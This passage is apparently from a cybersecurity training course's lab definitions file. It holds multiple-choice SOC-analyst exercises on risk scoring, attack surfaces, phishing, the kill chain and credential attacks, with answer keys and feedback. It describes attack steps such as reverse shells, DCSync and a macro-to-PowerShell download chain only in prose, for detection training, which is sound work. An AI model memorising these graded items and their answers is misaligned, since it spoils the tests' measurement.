            correct: 'Correct! Known exploit + internet-facing + 90 days unpatched = almost certain attack. Customer portal = catastrophic impact.',
            incorrect: 'Public exploit + internet exposure + 90 days = attackers WILL find it. Customer-facing = maximum business impact.'
          }
        },
        learningOutcome: 'Calculate risk scores for critical assets',
        consequence: {
          correct: { message: 'Risk correctly assessed', terminalOutput: ['[RISK] Web Server: CRITICAL (25/25)', '[RISK] Action: Emergency patching required'] },
          incorrect: { message: 'Risk underestimated — patch delayed', riskScoreChange: 10 }
        }
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Assess: Internal Printer',
        instruction: 'Asset: Network printer in office\n\nFactors:\n• Not internet-facing\n• Default credentials unchanged\n• Prints internal documents (some confidential)\n\nWhat is the risk level?',
        validation: {
          type: 'select',
          options: [
            { id: 'medium', label: 'Likelihood: 3 × Impact: 2 = 6 MEDIUM — Internal access, default creds, limited data', isCorrect: true },
            { id: 'critical', label: 'Likelihood: 5 × Impact: 5 = 25 CRITICAL', isCorrect: false },
            { id: 'low', label: 'Likelihood: 1 × Impact: 1 = 1 LOW', isCorrect: false },
            { id: 'high', label: 'Likelihood: 4 × Impact: 4 = 16 HIGH', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Internal-only reduces likelihood. Default creds are bad but impact is limited to printed documents.',
            incorrect: 'Not internet-facing lowers likelihood. Printers have limited data — risk is real but moderate.'
          }
        },
        learningOutcome: 'Avoid over- or under-estimating risk for non-critical assets'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Select the Right Control',
        instruction: 'The unpatched web server (Risk: 25/CRITICAL) needs mitigation.\n\nWhich control combination is MOST effective?',
        validation: {
          type: 'select',
          options: [
            { id: 'patch_waf', label: 'Emergency patch + WAF (Web Application Firewall) + enhanced monitoring', isCorrect: true },
            { id: 'antivirus', label: 'Install antivirus on the server', isCorrect: false },
            { id: 'password', label: 'Change all passwords', isCorrect: false },
            { id: 'monitor', label: 'Monitor more closely and hope for the best', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Patch fixes the vulnerability, WAF provides defense-in-depth, monitoring detects exploitation attempts.',
            incorrect: 'Match the control to the risk. An unpatched vulnerability needs patching + additional defense layers.'
          }
        },
        learningOutcome: 'Select controls proportionate to risk level'
      },
      {
        id: 4,
        phase: 'takeaway',
        title: 'Risk Assessment Complete',
        instruction: 'Risk assessment fundamentals:\n\n✓ Risk = Likelihood × Impact (1-25 scale)\n✓ Internet-facing + known exploit = maximum likelihood\n✓ Revenue/customer impact = maximum severity\n✓ Controls must match risk level\n✓ Not all risks need the same response\n\nSOC analysts use risk to PRIORITIZE — you can\'t fix everything at once.',
        learningOutcome: 'Apply risk assessment to prioritize security actions',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Risk Assessment Engine',
          '[LAB] Achievement: Risk Calculator 📊',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 3: Attack Surface Mapping (Guided)
  {
    id: 'lab-m4-attack-surface',
    title: 'Attack Surface Mapping — Find Every Door',
    description: 'Map an organization\'s attack surface: external services, user entry points, third-party connections, and physical access.',
    moduleId: 4,
    difficulty: 'beginner',
    duration: 25,
    objectives: ['Map external attack surface', 'Identify internal attack vectors', 'Prioritize surface reduction'],
    prerequisites: [],
    passingScore: 70,
    tags: ['attack-surface', 'vectors', 'mapping', 'reduction'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'What is an Attack Surface?',
        instruction: 'The attack surface is EVERY point where an attacker can try to enter or extract data:\n\n• EXTERNAL: Internet-facing services, web apps, email, VPN\n• HUMAN: Phishing, social engineering, credential theft\n• THIRD-PARTY: Vendor connections, APIs, supply chain\n• PHYSICAL: Office access, USB ports, visitor networks\n\nSmaller surface = harder to attack.',
        learningOutcome: 'Understand the four categories of attack surface',
        terminalOutput: [
          '[SURFACE] TechCorp Attack Surface Assessment',
          '[SURFACE] External endpoints: 12',
          '[SURFACE] User entry points: 2,500',
          '[SURFACE] Third-party connections: 8',
          '[SURFACE] Physical locations: 3'
        ]
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Which Expands the Surface Most?',
        instruction: 'TechCorp is considering these changes. Which increases the attack surface the MOST?\n\n1. Adding a guest WiFi network\n2. Enabling VPN for 500 remote workers\n3. Connecting to a third-party payroll API\n4. Opening a new office building',
        validation: {
          type: 'select',
          options: [
            { id: 'vpn', label: 'VPN for 500 remote workers — 500 new endpoints, home networks, varied security postures', isCorrect: true },
            { id: 'guest', label: 'Guest WiFi — Limited, isolated network', isCorrect: false },
            { id: 'api', label: 'Payroll API — Single controlled connection', isCorrect: false },
            { id: 'office', label: 'New office — Physical security only', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! 500 remote devices on home networks = 500 potential entry points. Each with unique vulnerabilities.',
            incorrect: 'Consider scale and control. 500 uncontrolled home networks vs a single managed connection.'
          }
        },
        learningOutcome: 'Assess relative attack surface expansion',
        consequence: {
          correct: { message: 'Largest risk identified', terminalOutput: ['[SURFACE] VPN expansion: +500 endpoints', '[SURFACE] Home network risk: Uncontrolled'] },
          incorrect: { message: 'Underestimated surface expansion', riskScoreChange: 5 }
        }
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Reduce the Surface',
        instruction: 'TechCorp has these internet-facing services:\n\n• Web portal (HTTPS) — Customer-facing ✓\n• Old test server (HTTP) — Forgotten, still running\n• FTP server — Used once for file transfer, still active\n• SSH — Admin remote access\n\nWhich should be removed FIRST?',
        validation: {
          type: 'select',
          options: [
            { id: 'ftp', label: 'FTP server — Unused, unencrypted, unnecessary exposure', isCorrect: true },
            { id: 'test', label: 'Old test server — Forgotten but might have data', isCorrect: false },
            { id: 'ssh', label: 'SSH — Restrict to VPN only', isCorrect: false },
            { id: 'web', label: 'Web portal — Most attacked surface', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Unused services should be eliminated first — zero business value, 100% unnecessary risk. FTP is also unencrypted.',
            incorrect: 'Remove services with zero business value first. FTP serves no current purpose and transmits in clear text.'
          }
        },
        learningOutcome: 'Prioritize attack surface reduction actions'
      },
      {
        id: 3,
        phase: 'takeaway',
        title: 'Attack Surface Mapping Complete',
        instruction: 'Attack surface management:\n\n✓ Four categories: External, Human, Third-party, Physical\n✓ More endpoints = larger surface = more risk\n✓ Eliminate unused services first\n✓ Every remote worker expands the surface\n✓ Surface reduction is continuous, not one-time\n\nAs a SOC analyst, you monitor the ENTIRE surface — knowing it helps you prioritize.',
        learningOutcome: 'Map and prioritize attack surface management',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Attack Surface Mapping',
          '[LAB] Achievement: Surface Scout 🗺️',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 4: TEST — Security Scenario (Independent)
  {
    id: 'lab-m4-security-test',
    title: 'TEST: Security Fundamentals — No Guidance',
    description: 'INDEPENDENT TEST. Apply CIA triad, risk assessment, and attack surface analysis to a multi-layered security scenario.',
    moduleId: 4,
    difficulty: 'beginner',
    duration: 25,
    objectives: ['Apply security fundamentals independently', 'Make risk-based decisions', 'Prioritize response actions'],
    prerequisites: ['Module 4 Labs 1-3'],
    passingScore: 75,
    tags: ['test', 'independent', 'fundamentals'],
    steps: [
      {
        id: 0,
        phase: 'hands_on',
        title: 'Scenario: Multi-Vector Attack',
        instruction: 'Three simultaneous alerts:\n\n1. Ransomware on 5 workstations (files encrypting)\n2. Customer database accessed from unknown IP\n3. Company website defaced with political message\n\nWhich CIA principle is EACH attacking?\n\nWhich combination correctly maps all three?',
        validation: {
          type: 'select',
          options: [
            { id: 'correct', label: '1=Availability, 2=Confidentiality, 3=Integrity', isCorrect: true },
            { id: 'wrong1', label: '1=Confidentiality, 2=Availability, 3=Integrity', isCorrect: false },
            { id: 'wrong2', label: '1=Integrity, 2=Confidentiality, 3=Availability', isCorrect: false },
            { id: 'wrong3', label: 'All three attack Confidentiality', isCorrect: false }
          ],
          feedback: {
            correct: 'Ransomware blocks access (Availability). Database access steals data (Confidentiality). Defacement alters content (Integrity).',
            incorrect: 'Map each attack to its PRIMARY CIA impact: encryption→access, unauthorized viewing→secrecy, modification→accuracy.'
          }
        },
        learningOutcome: 'Map real attacks to CIA triad independently',
        consequence: {
          correct: { message: 'CIA mapping correct', terminalOutput: ['[CIA] Ransomware → Availability', '[CIA] Data theft → Confidentiality', '[CIA] Defacement → Integrity'] },
          incorrect: { message: 'CIA analysis error — wrong response priority', riskScoreChange: 10 }
        },
        timeLimit: 60
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Prioritize Response',
        instruction: 'Same three incidents. You can only address one FIRST.\n\n1. Ransomware — 5 workstations, spreading\n2. Database breach — Customer PII exposed\n3. Website defacement — Visible to public\n\nWhich gets priority?',
        validation: {
          type: 'select',
          options: [
            { id: 'ransomware', label: 'Ransomware — Active, spreading, will cause more damage if delayed', isCorrect: true },
            { id: 'database', label: 'Database — Customer data is most valuable', isCorrect: false },
            { id: 'website', label: 'Website — Most visible, reputation damage', isCorrect: false },
            { id: 'all', label: 'All three equally — simultaneous response', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct. Ransomware is ACTIVELY SPREADING. Containing it prevents additional damage. The other two are already done — containment won\'t undo them.',
            incorrect: 'Prioritize ACTIVE, SPREADING threats over already-occurred events. Ransomware will encrypt MORE systems if not contained NOW.'
          }
        },
        learningOutcome: 'Prioritize incident response under pressure',
        consequence: {
          correct: { message: 'Ransomware contained — spread stopped', terminalOutput: ['[IR] Ransomware containment: 5 hosts isolated', '[IR] Spread halted'] },
          incorrect: { message: 'Ransomware spread to 10 more systems', alertsChange: 5, riskScoreChange: 20, slaImpact: 'breach' }
        },
        timeLimit: 45
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Risk-Based Resource Allocation',
        instruction: 'Post-incident, the CISO has budget for ONE major security investment.\n\nOptions:\n1. EDR on all endpoints (₹50L/year)\n2. Web Application Firewall (₹20L/year)\n3. Network segmentation overhaul (₹75L/year)\n4. Security awareness training (₹10L/year)\n\nBased on the attack pattern, which provides the MOST risk reduction?',
        validation: {
          type: 'select',
          options: [
            { id: 'edr', label: 'EDR — Would have detected and stopped ransomware before spread', isCorrect: true },
            { id: 'waf', label: 'WAF — Protects web applications only', isCorrect: false },
            { id: 'seg', label: 'Segmentation — Limits spread but doesn\'t detect', isCorrect: false },
            { id: 'training', label: 'Training — Cheapest but doesn\'t stop automated attacks', isCorrect: false }
          ],
          feedback: {
            correct: 'EDR would have detected ransomware execution, blocked it, and prevented spread. Addresses the highest-impact attack vector.',
            incorrect: 'Match investment to the attack that caused the most damage. Ransomware was the active spreading threat.'
          }
        },
        learningOutcome: 'Make risk-based security investment decisions',
        consequence: {
          correct: { message: 'Optimal security investment selected', terminalOutput: ['[BUDGET] EDR deployment approved', '[RISK] Expected risk reduction: 60%'] },
          incorrect: { message: 'Suboptimal investment — residual risk remains high', riskScoreChange: 5 }
        },
        timeLimit: 60
      },
      {
        id: 3,
        phase: 'takeaway',
        title: 'TEST COMPLETE',
        instruction: 'Independent security fundamentals test complete.\n\nThis test evaluated:\n✓ CIA triad application under pressure\n✓ Multi-incident prioritization\n✓ Risk-based decision making\n\nSecurity fundamentals are the lens through which every decision is made.',
        learningOutcome: 'Demonstrate independent security analysis capability',
        terminalOutput: [
          '[TEST] =============================================',
          '[TEST] INDEPENDENT TEST COMPLETE',
          '[TEST] Module 4: Core Security Fundamentals',
          '[TEST] Achievement: Security Analyst 🎖️',
          '[TEST] ============================================='
        ]
      }
    ]
  }
];

// ============================================================
// MODULE 5: Threat Landscape — 4 additional labs
// ============================================================

export const module5AdditionalLabs: LabDefinition[] = [
  // Lab 2: Phishing Detection (Guided)
  {
    id: 'lab-m5-phishing-detection',
    title: 'Phishing Detection — Spot the Lure',
    description: 'Analyze email samples for phishing indicators. Check sender addresses, URLs, urgency tactics, and attachments.',
    moduleId: 5,
    difficulty: 'beginner',
    duration: 25,
    objectives: ['Identify sender spoofing', 'Detect malicious URLs', 'Recognize urgency-based social engineering'],
    prerequisites: [],
    passingScore: 70,
    tags: ['phishing', 'email', 'social-engineering', 'detection'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Phishing: The #1 Attack Vector',
        instruction: '91% of cyberattacks start with phishing. Attackers exploit:\n\n• AUTHORITY — "Your CEO needs this urgently"\n• URGENCY — "Account expires in 24 hours"\n• FEAR — "Suspicious login detected"\n• CURIOSITY — "Your package delivery update"\n• REWARD — "You won a prize"\n\nThe email is the weapon. The human is the target.',
        learningOutcome: 'Understand social engineering principles in phishing',
        terminalOutput: [
          '[PHISH] Email analysis module loaded',
          '[PHISH] Sample emails to analyze: 4',
          '[PHISH] Focus: Sender, URL, content, attachments'
        ]
      },
      {
        id: 1,
        phase: 'guided',
        title: 'Analyze Email 1',
        instruction: 'From: security@microsoft-account-verify.com\nSubject: URGENT: Unusual sign-in activity\nBody: "We detected unusual activity on your account. Click below to verify your identity within 24 hours or your account will be suspended."\nLink: https://microsoft-account-verify.com/verify\n\nHow many red flags?',
        validation: {
          type: 'select',
          options: [
            { id: 'four', label: 'FOUR — Spoofed domain, urgency, threat of suspension, non-Microsoft URL', isCorrect: true },
            { id: 'two', label: 'TWO — Just the urgency and link', isCorrect: false },
            { id: 'one', label: 'ONE — The link looks suspicious', isCorrect: false },
            { id: 'zero', label: 'ZERO — Microsoft does send these notifications', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! microsoft-account-verify.com is NOT microsoft.com. Plus urgency + threat + action pressure = classic phishing.',
            incorrect: 'Count: 1) Fake domain, 2) Urgency ("24 hours"), 3) Threat ("suspended"), 4) Non-Microsoft link.'
          }
        },
        learningOutcome: 'Identify multiple phishing indicators in one email',
        consequence: {
          correct: { message: 'Phishing correctly identified', terminalOutput: ['[PHISH] Email 1: CONFIRMED PHISHING', '[PHISH] Red flags: 4'] },
          incorrect: { message: 'Phishing indicators missed', riskScoreChange: 5 }
        }
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Analyze Email 2',
        instruction: 'From: priya.sharma@techcorp.com (your actual CEO)\nSubject: Quick favor\nBody: "Hey, I\'m stuck in a meeting. Can you buy 5 Amazon gift cards (₹10,000 each) and send me the codes? I\'ll reimburse you. Don\'t tell anyone — it\'s for a surprise."\n\nWhat type of attack is this?',
        validation: {
          type: 'select',
          options: [
            { id: 'bec', label: 'Business Email Compromise (BEC) — CEO impersonation for financial fraud', isCorrect: true },
            { id: 'phishing', label: 'Standard phishing — Link-based attack', isCorrect: false },
            { id: 'legit', label: 'Legitimate — CEO might actually need this', isCorrect: false },
            { id: 'spam', label: 'Spam — Marketing email', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! BEC/CEO fraud: gift cards + urgency + secrecy + impersonation = financial scam. No links needed.',
            incorrect: 'Gift card requests + secrecy + CEO impersonation = Business Email Compromise. This costs organizations billions annually.'
          }
        },
        learningOutcome: 'Identify BEC attacks distinct from standard phishing',
        consequence: {
          correct: { message: 'BEC attempt detected', terminalOutput: ['[PHISH] BEC attempt: CEO impersonation', '[PHISH] Financial impact prevented: ₹50,000'] },
          incorrect: { message: 'BEC undetected — ₹50,000 sent to attacker', riskScoreChange: 10 }
        },
        timeLimit: 60
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Legitimate vs Phishing',
        instruction: 'From: no-reply@password.techcorp.com\nSubject: Password expiry reminder\nBody: "Your domain password expires in 7 days. Please change it via Settings > Change Password in the company portal."\nNo links in email body.\n\nLegitimate or phishing?',
        validation: {
          type: 'select',
          options: [
            { id: 'legit', label: 'LEGITIMATE — Official subdomain, no links, instructs to use known portal', isCorrect: true },
            { id: 'phish', label: 'PHISHING — Password-related emails are always suspicious', isCorrect: false },
            { id: 'uncertain', label: 'UNCERTAIN — Need IT to confirm', isCorrect: false },
            { id: 'spam', label: 'SPAM — Automated notification', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Official subdomain, no embedded links, directs to known internal process. This is how legitimate notifications should look.',
            incorrect: 'Not all security-themed emails are phishing. Check: sender domain, link presence, and whether instructions match known processes.'
          }
        },
        learningOutcome: 'Distinguish legitimate security notifications from phishing',
        consequence: {
          correct: { message: 'Correct assessment — no false alarm raised', terminalOutput: ['[PHISH] Email: LEGITIMATE notification'] },
          incorrect: { message: 'False alarm — unnecessary incident created', riskScoreChange: 3 }
        }
      },
      {
        id: 4,
        phase: 'takeaway',
        title: 'Phishing Detection Complete',
        instruction: 'Phishing detection skills:\n\n✓ Check sender domain carefully (microsoft-verify ≠ microsoft)\n✓ BEC doesn\'t need links — gift cards + urgency + secrecy\n✓ Legitimate emails direct to known processes, not embedded links\n✓ Urgency + fear + authority = social engineering\n\nYou are the last line of defense against phishing.',
        learningOutcome: 'Detect phishing across multiple attack types',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Phishing Detection',
          '[LAB] Achievement: Phish Catcher 🎣',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 3: Attack Chain Visualization (Guided)
  {
    id: 'lab-m5-attack-chain',
    title: 'Attack Chain — Trace the Kill Chain',
    description: 'Follow a complete attack from initial access through execution, persistence, lateral movement, and exfiltration. Identify the best disruption point.',
    moduleId: 5,
    difficulty: 'beginner',
    duration: 30,
    objectives: ['Understand kill chain stages', 'Identify disruption opportunities', 'Map defenses to attack stages'],
    prerequisites: [],
    passingScore: 70,
    tags: ['kill-chain', 'attack-chain', 'mitre', 'defense'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'The Cyber Kill Chain',
        instruction: 'Every attack follows a chain of stages:\n\n1. RECONNAISSANCE — Attacker researches target\n2. INITIAL ACCESS — Phishing email, exploit, stolen creds\n3. EXECUTION — Malware runs on victim system\n4. PERSISTENCE — Attacker ensures continued access\n5. LATERAL MOVEMENT — Spread to other systems\n6. COLLECTION — Gather target data\n7. EXFILTRATION — Steal the data\n\nBreak ANY link = attack fails.',
        learningOutcome: 'Understand the seven stages of a cyber attack',
        terminalOutput: [
          '[CHAIN] Attack Chain Simulator loaded',
          '[CHAIN] Scenario: Full attack lifecycle',
          '[CHAIN] Your task: Find the best disruption point'
        ]
      },
      {
        id: 1,
        phase: 'guided',
        title: 'Stage 1-2: Recon & Access',
        instruction: 'Attack timeline:\n\nDay 1 — Attacker finds TechCorp employees on LinkedIn\nDay 3 — Sends targeted phishing email to CFO\nDay 3 — CFO clicks link, enters credentials on fake portal\nDay 3 — Attacker logs into VPN with stolen creds\n\nWhich defense would have stopped this chain?',
        validation: {
          type: 'select',
          options: [
            { id: 'mfa', label: 'MFA on VPN — Stolen password alone wouldn\'t work', isCorrect: true },
            { id: 'firewall', label: 'Better firewall rules', isCorrect: false },
            { id: 'antivirus', label: 'Updated antivirus', isCorrect: false },
            { id: 'encryption', label: 'Encrypt all emails', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! MFA would have stopped credential-only access. Password alone = useless with MFA.',
            incorrect: 'The attack used STOLEN CREDENTIALS. What stops an attacker who has a valid password?'
          }
        },
        learningOutcome: 'Map defenses to early attack stages',
        consequence: {
          correct: { message: 'Chain disrupted at access stage', terminalOutput: ['[DEFENSE] MFA blocks credential-only access', '[CHAIN] Attack stopped at Stage 2'] },
          incorrect: { message: 'Attack proceeds — VPN access gained', riskScoreChange: 10 }
        }
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Stage 3-5: Execution to Lateral Movement',
        instruction: 'Attack continues (MFA wasn\'t deployed):\n\nDay 3 — Attacker uploads reverse shell to CFO workstation\nDay 4 — Creates scheduled task for persistence\nDay 4 — Scans internal network, finds Domain Controller\nDay 5 — Uses DCSync to extract all password hashes\n\nThe attack is at Stage 5 (Lateral Movement). Which detection would have caught it EARLIEST?',
        validation: {
          type: 'select',
          options: [
            { id: 'edr', label: 'EDR — Would detect reverse shell execution and scheduled task creation', isCorrect: true },
            { id: 'siem', label: 'SIEM — Would correlate VPN login with internal scan', isCorrect: false },
            { id: 'ndr', label: 'NDR — Would detect network scanning', isCorrect: false },
            { id: 'dlp', label: 'DLP — Would detect data movement', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! EDR detects at Stage 3 (Execution) — the earliest possible point. Reverse shell + scheduled task = immediate EDR alert.',
            incorrect: 'Think about which tool detects activity EARLIEST in the chain. Execution happens before scanning or data movement.'
          }
        },
        learningOutcome: 'Identify the earliest detection opportunity in an attack chain',
        consequence: {
          correct: { message: 'Early detection point identified', terminalOutput: ['[EDR] Would alert on: Reverse shell, scheduled task', '[CHAIN] Detection at Stage 3 — before lateral movement'] },
          incorrect: { message: 'Attack reached Domain Controller', riskScoreChange: 15 }
        },
        timeLimit: 90
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Stage 6-7: Collection & Exfiltration',
        instruction: 'Attack continues:\n\nDay 6 — Attacker accesses Finance file share (1.2TB)\nDay 7 — Compresses data, uploads to cloud storage via HTTPS\nDay 8 — Deploys ransomware as cover for data theft\n\nThe attack succeeded. Post-incident: Which single investment would have reduced the MOST damage?',
        validation: {
          type: 'select',
          options: [
            { id: 'seg', label: 'Network segmentation — Finance data isolated from compromised workstation', isCorrect: true },
            { id: 'backup', label: 'Better backups — Recover from ransomware', isCorrect: false },
            { id: 'training', label: 'CFO training — Prevent initial phishing', isCorrect: false },
            { id: 'dlp', label: 'DLP — Block data upload', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Segmentation would have prevented access to Finance data even after workstation compromise. Contains the blast radius.',
            incorrect: 'The biggest damage was 1.2TB of Finance data stolen. What would have prevented the attacker from reaching that data?'
          }
        },
        learningOutcome: 'Select defense-in-depth controls for maximum impact'
      },
      {
        id: 4,
        phase: 'takeaway',
        title: 'Attack Chain Complete',
        instruction: 'Kill chain disruption strategy:\n\n✓ MFA stops credential attacks (Stage 2)\n✓ EDR detects execution earliest (Stage 3)\n✓ Segmentation limits lateral movement (Stage 5)\n✓ DLP catches exfiltration (Stage 7)\n✓ Break ANY link = attack fails\n\nDefense-in-depth: Multiple controls at multiple stages.',
        learningOutcome: 'Map defensive controls to attack chain stages',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Attack Chain Analysis',
          '[LAB] Achievement: Chain Breaker ⛓️',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 4: Credential Attack Patterns (Guided)
  {
    id: 'lab-m5-credential-attacks',
    title: 'Credential Attacks — How Passwords Die',
    description: 'Understand brute force, credential stuffing, pass-the-hash, and keylogging. Identify each attack type from log evidence.',
    moduleId: 5,
    difficulty: 'beginner',
    duration: 25,
    objectives: ['Identify credential attack types', 'Read authentication logs for attack patterns', 'Recommend mitigations'],
    prerequisites: [],
    passingScore: 70,
    tags: ['credentials', 'brute-force', 'password', 'authentication'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Credential Attacks Overview',
        instruction: 'Attackers steal credentials through:\n\n• BRUTE FORCE — Try every password (slow, noisy)\n• CREDENTIAL STUFFING — Use leaked passwords from other breaches\n• PASSWORD SPRAYING — Try 1 common password against many accounts\n• PASS-THE-HASH — Steal password hash, use without cracking\n• KEYLOGGING — Record keystrokes to capture passwords\n\nEach leaves different evidence.',
        learningOutcome: 'Distinguish credential attack methods',
        terminalOutput: [
          '[AUTH] Credential attack analysis mode',
          '[AUTH] Log sources: Windows Security, VPN, M365',
          '[AUTH] Scenarios: 3 attack patterns'
        ]
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Identify Attack Pattern 1',
        instruction: 'Authentication log:\n\n• 4625 (Failed) admin@techcorp.com — password1 — 10:00:01\n• 4625 (Failed) admin@techcorp.com — password123 — 10:00:01\n• 4625 (Failed) admin@techcorp.com — admin123 — 10:00:02\n• 4625 (Failed) admin@techcorp.com — P@ssw0rd — 10:00:02\n... (500 more attempts in 2 minutes)\n\nAttack type?',
        validation: {
          type: 'select',
          options: [
            { id: 'brute', label: 'Brute Force — Many passwords tried against one account rapidly', isCorrect: true },
            { id: 'spray', label: 'Password Spraying — One password, many accounts', isCorrect: false },
            { id: 'stuffing', label: 'Credential Stuffing — Leaked credentials', isCorrect: false },
            { id: 'normal', label: 'Normal — User forgot password', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! 500 different passwords against ONE account in 2 minutes = automated brute force attack.',
            incorrect: 'One account, many passwords, automated speed = brute force. Spraying would try one password against many accounts.'
          }
        },
        learningOutcome: 'Identify brute force attacks from log evidence'
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Identify Attack Pattern 2',
        instruction: 'Authentication log:\n\n• 4625 (Failed) user1@techcorp.com — Winter2024! — 10:00:00\n• 4625 (Failed) user2@techcorp.com — Winter2024! — 10:00:01\n• 4625 (Failed) user3@techcorp.com — Winter2024! — 10:00:01\n• 4624 (SUCCESS) user47@techcorp.com — Winter2024! — 10:00:15\n... (200 accounts tried)\n\nAttack type?',
        validation: {
          type: 'select',
          options: [
            { id: 'spray', label: 'Password Spraying — One common password tested against many accounts', isCorrect: true },
            { id: 'brute', label: 'Brute Force — Many passwords tried', isCorrect: false },
            { id: 'stuffing', label: 'Credential Stuffing — Leaked database', isCorrect: false },
            { id: 'legit', label: 'Legitimate — Mass password reset', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Same password ("Winter2024!") against hundreds of accounts. Spraying avoids lockout thresholds because each account gets only one attempt.',
            incorrect: 'Notice: ONE password, MANY accounts. This is spraying — it avoids account lockout policies.'
          }
        },
        learningOutcome: 'Identify password spraying from log evidence'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Recommend Mitigation',
        instruction: 'Both attacks targeted TechCorp. Which single control would stop BOTH brute force AND password spraying?',
        validation: {
          type: 'select',
          options: [
            { id: 'mfa', label: 'Multi-Factor Authentication — Password alone becomes useless', isCorrect: true },
            { id: 'lockout', label: 'Account lockout — Lock after 5 failures', isCorrect: false },
            { id: 'complexity', label: 'Password complexity — Require special characters', isCorrect: false },
            { id: 'captcha', label: 'CAPTCHA — Block automated attempts', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! MFA makes stolen/guessed passwords useless for both attack types. Single most effective credential control.',
            incorrect: 'Lockout stops brute force but not spraying (only 1 attempt per account). MFA stops BOTH.'
          }
        },
        learningOutcome: 'Select effective mitigations for credential attacks'
      },
      {
        id: 4,
        phase: 'takeaway',
        title: 'Credential Attack Analysis Complete',
        instruction: 'Credential attack detection:\n\n✓ Brute force: Many passwords, one account, fast\n✓ Spraying: One password, many accounts, slow\n✓ Stuffing: Leaked credentials, varied success\n✓ MFA stops all password-based attacks\n\nPasswords are the weakest link. MFA is the strongest fix.',
        learningOutcome: 'Detect and mitigate credential-based attacks',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Credential Attacks',
          '[LAB] Achievement: Password Defender 🔐',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 5: TEST — Threat Identification (Independent)
  {
    id: 'lab-m5-threat-test',
    title: 'TEST: Threat Identification — No Guidance',
    description: 'INDEPENDENT TEST. Identify attack types, trace attack chains, and recommend defenses. No guidance provided.',
    moduleId: 5,
    difficulty: 'beginner',
    duration: 25,
    objectives: ['Identify attack types independently', 'Trace attack chains', 'Recommend proportionate defenses'],
    prerequisites: ['Module 5 Labs 1-4'],
    passingScore: 75,
    tags: ['test', 'independent', 'threats', 'identification'],
    steps: [
      {
        id: 0,
        phase: 'hands_on',
        title: 'Identify the Attack',
        instruction: 'Incident report:\n\n• Employee received email from "HR" with "Salary_Revision_2024.xlsm"\n• Opened attachment → Excel macro executed\n• Process: excel.exe → mshta.exe → powershell.exe\n• PowerShell downloaded file from 91.215.85.10\n• New scheduled task created: "WindowsUpdate"\n\nWhat attack stages are visible?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'access', label: 'Initial Access — Phishing with malicious attachment', isCorrect: true },
            { id: 'execution', label: 'Execution — Macro → mshta → powershell chain', isCorrect: true },
            { id: 'persistence', label: 'Persistence — Scheduled task created', isCorrect: true },
            { id: 'exfil', label: 'Exfiltration — Data stolen', isCorrect: false },
            { id: 'recon', label: 'Reconnaissance — Network scanning', isCorrect: false }
          ],
          feedback: {
            correct: 'All three stages visible: phishing (access), macro chain (execution), scheduled task (persistence).',
            incorrect: 'Map observable evidence to kill chain stages. Look at what happened, not what might happen.',
            partial: 'Partially correct. Check all observable activities against kill chain stages.'
          }
        },
        learningOutcome: 'Map incident evidence to kill chain stages',
        consequence: {
          correct: { message: 'Attack stages correctly mapped', terminalOutput: ['[CHAIN] Stages identified: Access, Execution, Persistence'] },
          incorrect: { message: 'Incomplete analysis', riskScoreChange: 10 }
        },
        timeLimit: 75
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Classify the Malware',
        instruction: 'Post-execution behavior observed:\n\n• Outbound connection: 91.215.85.10:443 every 60 seconds\n• Keylogger component capturing all keystrokes\n• Screenshot capture every 30 seconds\n• All data sent to C2 server\n\nMalware classification?',
        validation: {
          type: 'select',
          options: [
            { id: 'rat', label: 'RAT (Remote Access Trojan) with spyware capabilities', isCorrect: true },
            { id: 'ransomware', label: 'Ransomware — Will encrypt files soon', isCorrect: false },
            { id: 'worm', label: 'Worm — Self-spreading malware', isCorrect: false },
            { id: 'adware', label: 'Adware — Displaying unwanted ads', isCorrect: false }
          ],
          feedback: {
            correct: 'C2 beacon + keylogger + screenshots = RAT with surveillance capabilities. Attacker has full remote access.',
            incorrect: 'Remote control + keystroke capture + screen capture = Remote Access Trojan surveillance toolkit.'
          }
        },
        learningOutcome: 'Classify malware by behavioral analysis',
        consequence: {
